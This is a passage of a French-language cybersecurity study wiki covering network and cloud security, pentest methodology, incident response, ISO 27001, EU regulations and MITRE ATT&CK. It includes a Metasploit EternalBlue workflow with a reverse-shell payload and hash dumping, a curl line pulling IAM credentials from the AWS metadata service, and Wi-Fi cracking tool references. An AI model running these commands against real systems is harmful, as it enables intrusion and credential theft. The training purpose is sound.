- **Snort** : IDS/IPS réseau par signatures (le standard historique)
- **Suricata** : alternative moderne à Snort, multi-thread
- **Zeek (Bro)** : analyse comportementale du réseau (logs structurés)
- **OSSEC / Wazuh** : HIDS + SIEM open source

### 7.4 Segmentation réseau

**Zones typiques :**

```
Internet
    ↓
[Firewall externe]
    ↓
DMZ (serveurs web, reverse proxy, mail)
    ↓
[Firewall interne]
    ↓
LAN utilisateurs ←→ VLAN serveurs ←→ VLAN administration
                          ↓
                    VLAN OT (isolé)
```

**Règles de segmentation :**
- Un VLAN par type de ressources (serveurs, postes, IoT, OT)
- Pas de communication directe entre VLAN sans passage par le firewall
- Réseau d'administration (OOB) séparé physiquement si possible
- Surveillance des flux inter-VLAN

### 7.5 Sécurité Wi-Fi

| Protocole | Statut | Commentaire |
|-----------|--------|-------------|
| WEP | Cassé | Interdit |
| WPA | Cassé | Interdit |
| WPA2-Personal (PSK) | Acceptable | Vulnérable aux attaques sur la passphrase |
| WPA2-Enterprise (802.1X) | Recommandé | Authentification par certificat ou RADIUS |
| WPA3 | Standard actuel | SAE remplace PSK, résistant aux attaques hors-ligne |

**Attaques Wi-Fi :**
- **WPA2 PSK handshake capture** : `airodump-ng` + `aircrack-ng` pour crack offline
- **Evil Twin** : faux AP avec même SSID → interception
- **PMKID attack** : crack sans client connecté
- **Deauthentication DoS** : injection de trames deauth (pré-802.11w)

---

## 8. Cloud Security

### 8.1 Modèles de responsabilité partagée

```
On-Premises : je suis responsable de TOUT
IaaS        : fournisseur = physique, réseau, hyperviseur
              moi = OS, middleware, runtime, appli, données
PaaS        : fournisseur = + OS, middleware, runtime
              moi = appli, données
SaaS        : fournisseur = tout sauf données et accès
              moi = données, IAM
```

### 8.2 AWS Security

**IAM (Identity and Access Management) :**

```json
// Exemple de policy IAM (principe du moindre privilège)
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": ["s3:GetObject", "s3:PutObject"],
      "Resource": "arn:aws:s3:::mon-bucket/*"
    }
  ]
}
```

**Mauvaises configurations AWS fréquentes (CTF & pentest) :**
- S3 bucket public en lecture/écriture
- IMDSv1 actif (accessible sans token) → `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/`
- Security groups trop permissifs (0.0.0.0/0 sur port 22, 3389)
- Secrets stockés en clair dans les variables d'environnement Lambda
- Rôles IAM avec politique `*:*` (admin implicite)
- CloudTrail désactivé (absence de logs)

**Outils cloud security :**
- **Prowler** : audit de configuration AWS/Azure/GCP
- **ScoutSuite** : audit multi-cloud
- **Pacu** : framework exploitation AWS
- **CloudMapper** : cartographie des ressources AWS
- **Trivy** : scan de vulnérabilités containers et IaC

### 8.3 Container Security (Docker / Kubernetes)

**Docker — hardening :**

```bash
# Ne pas tourner en root dans le conteneur
USER appuser

# Limiter les capabilities
docker run --cap-drop=ALL --cap-add=NET_BIND_SERVICE image

# Système de fichiers en lecture seule
docker run --read-only image

# Pas de montage du socket Docker (/var/run/docker.sock = root équivalent)

# Scan d'image
trivy image mon-image:latest
```

**Kubernetes — risques principaux :**
- API server exposé sans authentification
- `hostPID: true` / `hostNetwork: true` dans un Pod → évasion de conteneur
- `privileged: true` → accès root à l'hôte
- RBAC mal configuré (permissions trop larges sur serviceaccounts)
- etcd non chiffré / accessible

---

## 9. Sécurité Offensive — Méthodologie & Outils

### 9.1 Méthodologie pentest (phases)

```
1. RECONNAISSANCE (passive + active)
   └── OSINT, DNS, WHOIS, Shodan, scan réseau

2. SCANNING & ENUMÉRATION
   └── Nmap, Nikto, dirb/gobuster, enum4linux

3. EXPLOITATION
   └── Metasploit, exploits manuels, CVE ciblées

4. POST-EXPLOITATION
   └── PrivEsc, lateral movement, persistence, pivoting

5. REPORTING
   └── Findings, CVSS scores, recommandations
```

### 9.2 Nmap — cheatsheet essentiel

```bash
# Découverte d'hôtes
nmap -sn 192.168.1.0/24           # Ping scan, pas de port scan

# Scan de base
nmap -sV -sC 192.168.1.100        # Version + scripts par défaut

# Scan complet
nmap -A -T4 -p- 192.168.1.100     # OS, version, scripts, tous les ports

# Scan furtif (SYN, pas de connexion complète)
nmap -sS -p 1-1000 192.168.1.100  # Nécessite root

# Scan UDP (lent)
nmap -sU --top-ports 20 192.168.1.100

# Export de résultats
nmap -oA scan_results 192.168.1.100   # XML + grepable + normal

# NSE scripts utiles
nmap --script vuln 192.168.1.100      # Scan de vulnérabilités
nmap --script smb-vuln-* 192.168.1.100  # Vulnérabilités SMB
```

### 9.3 Metasploit — workflow

```bash
msfconsole

# Recherche d'exploit
search type:exploit platform:windows eternalblue

# Utiliser un module
use exploit/windows/smb/ms17_010_eternalblue

# Configurer
show options
set RHOSTS 192.168.1.100
set LHOST 192.168.1.50
set LPORT 4444
set payload windows/x64/meterpreter/reverse_tcp

# Lancer
run

# Post-exploitation meterpreter
getuid           # utilisateur actuel
getsystem        # tentative privesc
hashdump         # dump des hashes locaux
run post/multi/recon/local_exploit_suggester
```

### 9.4 CVSS — Scoring des vulnérabilités

**CVSS v3.1 — Métriques de base :**

| Métrique | Valeurs |
|----------|---------|
| Attack Vector (AV) | Network / Adjacent / Local / Physical |
| Attack Complexity (AC) | Low / High |
| Privileges Required (PR) | None / Low / High |
| User Interaction (UI) | None / Required |
| Scope (S) | Unchanged / Changed |
| Confidentiality (C) | None / Low / High |
| Integrity (I) | None / Low / High |
| Availability (A) | None / Low / High |

**Score final :**

| Score | Sévérité |
|-------|----------|
| 0.0 | None |
| 0.1 – 3.9 | Low |
| 4.0 – 6.9 | Medium |
| 7.0 – 8.9 | High |
| 9.0 – 10.0 | Critical |

---

## 10. DFIR — Réponse à incident & Forensics

### 10.1 Cycle de réponse à incident (PICERL)

```
P — Préparation     : CSIRT, playbooks, outils déployés, exercices
I — Identification  : détection de l'incident, classification
C — Confinement     : limiter la propagation (court terme + long terme)
E — Éradication     : supprimer la cause racine (malware, accès non autorisé)
R — Restauration    : remettre les systèmes en production
L — Leçons apprises : post-mortem, amélioration du SMSI
```

### 10.2 Kill Chain Cyber (Lockheed Martin)

| Étape | Description | Indicateurs typiques |
|-------|-------------|---------------------|
| 1. Reconnaissance | OSINT, scan passif | — |
| 2. Weaponization | Création du payload | — |
| 3. Delivery | Phishing, USB, watering hole | Email malveillant, téléchargement suspect |
| 4. Exploitation | Exécution de la vulnérabilité | Process inattendu, crash |
| 5. Installation | Backdoor, persistance | Nouveau service, clé Run, tâche planifiée |
| 6. Command & Control (C2) | Communication avec l'attaquant | Connexions DNS inhabituelles, beaconing |
| 7. Actions on objectives | Exfiltration, chiffrement, sabotage | Transfert de données, encryption |

### 10.3 Forensics numérique — principes

**Ordre de volatilité (collecter du plus volatile au moins volatile) :**

```
1. Registres CPU, cache
2. Mémoire vive (RAM)
3. Tables réseau (connexions actives, ARP, routes)
4. Processus en cours
5. Disque dur / SSD
6. Logs distants / SIEM
7. Archives / backups
```

**Commandes forensics Linux (triage initial) :**

```bash
# Connexions réseau actives
ss -tulnp
netstat -tulnp

# Processus suspects
ps auxf
lsof -i                    # fichiers ouverts + connexions

# Persistence — crontabs
crontab -l
cat /etc/crontab
ls -la /etc/cron.*

# Persistence — services
systemctl list-units --type=service

# Fichiers récemment modifiés
find / -mtime -1 -type f 2>/dev/null

# Utilisateurs connectés
who
last
lastlog

# Hachage pour preuve d'intégrité
sha256sum fichier_suspect
```

**Commandes forensics Windows :**

```powershell
# Connexions réseau
netstat -ano

# Processus
Get-Process | Format-List *
tasklist /v

# Connexions réseau avec PID
Get-NetTCPConnection | Where-Object {$_.State -eq "Established"}

# Derniers fichiers modifiés
Get-ChildItem -Path C:\ -Recurse -ErrorAction SilentlyContinue |
  Where-Object {$_.LastWriteTime -gt (Get-Date).AddDays(-1)} |
  Sort-Object LastWriteTime -Descending

# Logs de sécurité
Get-WinEvent -LogName Security -MaxEvents 100 |
  Where-Object {$_.Id -in @(4624,4625,4648,4720)}
```

### 10.4 Analyse de malware — bases

**Types de malwares :**

| Type | Description |
|------|-------------|
| Virus | Se réplique en infectant d'autres fichiers |
| Ver (Worm) | Se propage seul sur le réseau sans fichier hôte |
| Trojan | Fonctionne en apparence normalement, cache une backdoor |
| Ransomware | Chiffre les données + demande rançon |
| RAT | Remote Access Trojan — contrôle à distance complet |
| Rootkit | Se cache dans l'OS (userland ou kernel) |
| Keylogger | Enregistre les frappes clavier |
| Dropper | Télécharge et exécute d'autres malwares |
| Loader | Charge un payload en mémoire (fileless) |
| Botnet | Ensemble de machines compromises coordonnées |

**Outils d'analyse statique :**
- `file` + `strings` : informations basiques sur le binaire
- `binwalk` : extraction de firmware
- `Ghidra` / `IDA Pro` : désassemblage et décompilation
- `pestudio` : analyse PE (Windows)
- `VirusTotal` : hash + analyse multi-antivirus

**Outils d'analyse dynamique (sandbox) :**
- `Any.run` : sandbox interactive en ligne
- `Cuckoo Sandbox` : sandbox automatisée open source
- `Procmon / Process Monitor` : activité système en temps réel (Windows)

---

## 11. GRC — Gouvernance, Risque & Conformité

### 11.1 ISO 27001 — Structure

**ISO 27001 est le standard international pour les Systèmes de Management de la Sécurité de l'Information (SMSI).**

**Structure de la norme :**

```
Clauses 4 à 10 (obligatoires pour la certification) :
4  — Contexte de l'organisation
5  — Leadership et engagement
6  — Planification (gestion des risques, objectifs)
7  — Support (compétences, communication, documentation)
8  — Exploitation (mise en œuvre des contrôles)
9  — Évaluation des performances (audits, revues)
10 — Amélioration (non-conformités, actions correctives)

Annexe A (114 contrôles de référence, en 14 domaines) :
A.5  — Politiques de sécurité
A.6  — Organisation de la sécurité
A.7  — Sécurité RH
A.8  — Gestion des actifs
A.9  — Contrôle d'accès
A.10 — Cryptographie
A.11 — Sécurité physique
A.12 — Sécurité exploitation
A.13 — Sécurité réseau
A.14 — Acquisition / développement
A.15 — Relations fournisseurs
A.16 — Gestion des incidents
A.17 — Continuité d'activité
A.18 — Conformité
```

**ISO 27002** : guide de bonnes pratiques pour l'implémentation des contrôles ISO 27001. C'est le "comment" alors que 27001 est le "quoi".

### 11.2 EBIOS Risk Manager

EBIOS RM est la méthode française d'analyse de risque cyber, publiée par l'ANSSI.

**5 ateliers EBIOS RM :**

```
Atelier 1 — Cadrage et socle de sécurité
  → Définir le périmètre, identifier les valeurs métier, cartographier les biens supports
  → Inventorier les mesures existantes

Atelier 2 — Sources de risque
  → Identifier les attaquants potentiels (SR)
  → Définir leurs objectifs visés (OV)

Atelier 3 — Scénarios stratégiques
  → Construire des scénarios d'attaque à haut niveau (chemin d'attaque)
  → Évaluer la vraisemblance et gravité

Atelier 4 — Scénarios opérationnels
  → Décomposer en scénarios techniques (modes opératoires)
  → Niveau de risque résiduel

Atelier 5 — Traitement du risque
  → Définir les mesures de sécurité
  → Plan de traitement des risques (PTR)
  → Risques résiduels acceptés
```

**Traitements possibles d'un risque :**
- **Réduction** : mesures techniques ou organisationnelles
- **Acceptation** : risque jugé tolérable
- **Transfert** : assurance cyber, contractualisation
- **Refus/Évitement** : abandon de l'activité génératrice de risque

### 11.3 Réglementations majeures

**NIS 2 (Directive EU 2022/2555) :**

```
Entrée en vigueur : octobre 2024
Périmètre : entités essentielles (EE) et importantes (EI)
  → Énergie, transports, santé, eau, finance, infrastructures numériques, etc.

Obligations principales :
- Mise en place d'une gestion des risques cyber
- Signalement d'incidents sous 24h (alerte initiale) / 72h (rapport)
- Tests de pénétration et audits réguliers
- Sécurité de la chaîne d'approvisionnement
- Responsabilité des dirigeants

Sanctions : jusqu'à 10 millions € ou 2% du CA mondial (EE)
            jusqu'à 7 millions € ou 1.4% CA mondial (EI)
```

**DORA (Digital Operational Resilience Act — EU 2022/2554) :**

```
Entrée en vigueur : janvier 2025
Périmètre : secteur financier (banques, assurances, fonds, PSP, etc.)

5 piliers DORA :
1. Gestion des risques ICT
2. Gestion, classification et reporting des incidents ICT
3. Tests de résilience opérationnelle numérique (TLPT)
4. Gestion du risque tiers (fournisseurs cloud, ESN)
5. Partage d'information sur les menaces
```

**RGPD (Règlement UE 2016/679) :**

```
Principes fondamentaux :
- Licéité, loyauté, transparence
- Limitation des finalités
- Minimisation des données
- Exactitude
- Limitation de conservation
- Intégrité et confidentialité

Droits des personnes :
- Accès (Art. 15)
- Rectification (Art. 16)
- Effacement (Art. 17)
- Portabilité (Art. 20)
- Opposition (Art. 21)
- Limitation du traitement (Art. 18)

Obligations du DPO :
- Tenir le registre des traitements
- Conduire les DPIA (Data Protection Impact Assessment)
- Notifier les violations dans les 72h à la CNIL
```

**LPM — Loi de Programmation Militaire (France) :**
Concerne les Opérateurs d'Importance Vitale (OIV). Impose des mesures de sécurité renforcées, audits ANSSI, signalement d'incidents. 12 secteurs d'activités d'importance vitale (SAIV).

### 11.4 PSSI — Politique de Sécurité des Systèmes d'Information

La PSSI est le document cadre qui formalise la stratégie de sécurité d'une organisation.

**Contenu type d'une PSSI :**

```
1. Champ d'application et objectifs
2. Contexte organisationnel et réglementaire
3. Analyse de risques (synthèse)
4. Principes directeurs et règles de sécurité
   - Contrôle d'accès
   - Gestion des identités
   - Sécurité réseau
   - Sécurité des développements
   - Gestion des incidents
   - Continuité d'activité
5. Rôles et responsabilités (RSSI, DPO, MOA, MOE)
6. Conformité et sanctions
7. Plan de révision
```

### 11.5 Audit de sécurité ISO 27001

**Phases d'un audit de certification :**

```
Audit blanc (pré-audit interne) :
→ Évaluation de la maturité avant certification

Audit de certification phase 1 :
→ Revue documentaire (SMSI, PSSI, procédures)
→ Vérification du respect des clauses 4-10

Audit de certification phase 2 :
→ Tests sur site, interviews, échantillonnage
→ Vérification de l'implémentation effective des contrôles
→ Observation des processus

Types de constatations :
- Non-conformité majeure : met en cause le SMSI → certificat non accordé
- Non-conformité mineure : écart ponctuel → plan d'actions requis
- Observation : point d'amélioration sans impact sur la certification
```

---

## 12. Threat Intelligence & MITRE ATT&CK

### 12.1 Framework MITRE ATT&CK

**14 tactiques (colonnes de la matrice Enterprise) :**

| ID | Tactique | Description |
|----|---------|-------------|
| TA0043 | Reconnaissance | Collecte d'infos sur la cible |
| TA0042 | Resource Development | Acquisition d'infrastructure d'attaque |
| TA0001 | Initial Access | Entrée initiale dans le SI |
| TA0002 | Execution | Exécution de code malveillant |
| TA0003 | Persistence | Maintien de l'accès |
| TA0004 | Privilege Escalation | Élévation de privilèges |
| TA0005 | Defense Evasion | Contournement des détections |
| TA0006 | Credential Access | Vol de credentials |
| TA0007 | Discovery | Reconnaissance interne |
| TA0008 | Lateral Movement | Déplacement dans le SI |
| TA0009 | Collection | Collecte des données d'intérêt |
| TA0011 | Command and Control | Communication avec l'attaquant |
| TA0010 | Exfiltration | Extraction des données |
| TA0040 | Impact | Sabotage, chiffrement, destruction |

**Techniques notables :**

| Technique | ID | Description |
|-----------|-----|-------------|
| Spearphishing | T1566 | Phishing ciblé (email, lien, pièce jointe) |
| Valid Accounts | T1078 | Utilisation de credentials légitimes volés |
| PowerShell | T1059.001 | Exécution via PowerShell |
| Scheduled Task | T1053 | Persistance via tâche planifiée |
| Pass-the-Hash | T1550.002 | Auth avec hash NTLM |
| Kerberoasting | T1558.003 | Vol de tickets de service |
| DCShadow | T1207 | Manipulation AD via faux DC |
| Living off the Land | T1218 | Utilisation de binaires légitimes (LOLBins) |
| DNS Tunneling | T1071.004 | C2 via requêtes DNS |
| Data Encrypted for Impact | T1486 | Ransomware |

### 12.2 Cyber Kill Chain vs MITRE ATT&CK

| Critère | Kill Chain | MITRE ATT&CK |
|---------|-----------|-------------|
| Granularité | Macro (7 étapes) | Micro (centaines de techniques) |
| Usage | Compréhension narrative | Détection, SOC, threat hunting |
| Modèle | Linéaire | Matriciel |
| Mises à jour | Statique | Maintenu en continu par MITRE |
| Idéal pour | Communication avec le management | Ingénieurs sécurité, blue team |

### 12.3 Threat Intelligence — niveaux

| Niveau | Type | Destinataires | Exemples |
|--------|------|--------------|---------|
| Stratégique | Tendances, acteurs, géopolitique | COMEX, RSSI | Rapport ANSSI, thematic reports |
| Opérationnel | TTP des groupes APT | SOC manager, RSSI | Rapports d'incidents, playbooks |
| Tactique | IoC, signatures | Analystes SOC | IPs, hashes, domains, YARA rules |

**IoC (Indicators of Compromise) :**
- Hashes de fichiers malveillants (MD5, SHA256)
- Adresses IP de C2
- Domaines malveillants
- URLs de distribution
- Clés de registre
- Chemins de fichiers caractéristiques

**Plateformes TI open source :**
- **MISP** : partage d'IoC en communauté
- **OpenCTI** : gestion et analyse de la threat intelligence
- **TheHive** : gestion de cas d'incidents
- **Cortex** : analyseurs automatisés pour TheHive

---

## 13. Sécurité des données & RGPD

### 13.1 Classification des données

**Niveaux de classification (exemple entreprise) :**

| Niveau | Description | Exemples |
|--------|-------------|---------|
| Public | Librement diffusable | Plaquette commerciale, site web |
| Interne | Usage interne uniquement | Procédures internes, organigramme |
| Confidentiel | Accès sur besoin d'en connaître | Données clients, contrats |
| Secret/Restreint | Accès très limité | RH, données financières sensibles |

**Pour données personnelles (RGPD) :**
- Données personnelles classiques : nom, email, adresse, IP
- Données sensibles (Art. 9) : origine raciale, santé, orientation sexuelle, données biométriques, convictions religieuses/politiques → traitement en principe interdit sauf exceptions

### 13.2 DLP — Data Loss Prevention

Techniques DLP :
- **DLP réseau** : inspection du trafic sortant (email, web, transferts)
- **DLP endpoint** : contrôle sur le poste (USB, copie, screenshot)
- **DLP cloud** : CASB (Cloud Access Security Broker)

Mécanismes de détection :
- Correspondance d'empreintes (fingerprinting)
- Expressions régulières (numéro de CB, IBAN, NIR)
- Classification ML
- Watermarking

### 13.3 Chiffrement des données au repos et en transit

```
En transit :
- TLS 1.3 (HTTPS, API, SMTP, LDAPS, etc.)
- IPsec (réseau)
- WireGuard / OpenVPN (tunnels)

Au repos :
- Chiffrement disque : BitLocker, LUKS, FileVault
- Chiffrement base de données : TDE (Transparent Data Encryption)
- Chiffrement au niveau champ : AES-256-GCM avec gestion de clés (HSM, KMS)
- Object storage : SSE-S3, SSE-KMS (AWS)

Gestion des clés (KMS) :
- AWS KMS, Azure Key Vault, Google Cloud KMS
- HSM (Hardware Security Module) pour les clés de plus haute sensibilité
- Rotation régulière des clés (au minimum annuelle)
- Séparation des rôles : gestionnaire des clés ≠ utilisateur des clés
```

---

## 14. Glossaire des termes clés

| Terme | Définition |
|-------|-----------|
| APT | Advanced Persistent Threat — attaquant sophistiqué et persistant (souvent étatique) |
| Attack surface | Ensemble des points d'entrée exposés à un attaquant |
| Backdoor | Accès caché à un système |
| Blue team | Équipe défensive |
| Bug bounty | Programme de récompense pour la divulgation de vulnérabilités |
| CASB | Cloud Access Security Broker |
| C2 / C&C | Command and Control — infrastructure de pilotage d'un malware |
| CVE | Common Vulnerabilities and Exposures — identifiant standardisé de vulnérabilité |
| CVSS | Common Vulnerability Scoring System |
| CSIRT | Computer Security Incident Response Team |
| Defense in depth | Défense en profondeur, couches multiples de sécurité |
| DLP | Data Loss Prevention |
| DMZ | Demilitarized Zone — réseau tampon entre Internet et LAN |
| EDR | Endpoint Detection and Response |
| Exploit | Code tirant parti d'une vulnérabilité |
| Fileless malware | Malware sans fichier sur le disque (exécution en mémoire) |
| FP / FN | Faux positif / Faux négatif (détection IDS/antivirus) |
| Hardening | Durcissement de la configuration d'un système |
| HSM | Hardware Security Module |
| IoC | Indicator of Compromise |
| Lateral movement | Déplacement d'un attaquant d'un système à un autre dans le SI |
| LOLBins | Living Off the Land Binaries — binaires légitimes utilisés à des fins malveillantes |
| MFA | Multi-Factor Authentication |
| NGFW | Next Generation Firewall |
| OT | Operational Technology — systèmes industriels (SCADA, ICS) |
| Payload | Code malveillant embarqué dans un vecteur d'attaque |
| Pentest | Test d'intrusion |
| Pivot | Utiliser un système compromis pour attaquer d'autres cibles |
| PoC | Proof of Concept — démonstration de faisabilité d'une attaque |
| Purple team | Collaboration red team + blue team |
| RBAC | Role-Based Access Control |
| Red team | Équipe offensive simulant des attaquants réels |
| Reverse shell | Connexion initiée par la victime vers l'attaquant |
| RSSI | Responsable de la Sécurité des Systèmes d'Information |
| SIEM | Security Information and Event Management |
| SMSI | Système de Management de la Sécurité de l'Information |
| SOC | Security Operations Center |
| Threat hunting | Recherche proactive de compromissions non détectées |
| TTP | Tactics, Techniques and Procedures |
| VPN | Virtual Private Network |
| WAF | Web Application Firewall |
| XDR | Extended Detection and Response |
| Zero-day | Vulnérabilité non corrigée et non connue publiquement |
| ZTNA | Zero Trust Network Access |

---

*Wiki généré en mai 2026 — à réviser annuellement ou lors de mises à jour majeures des standards.*
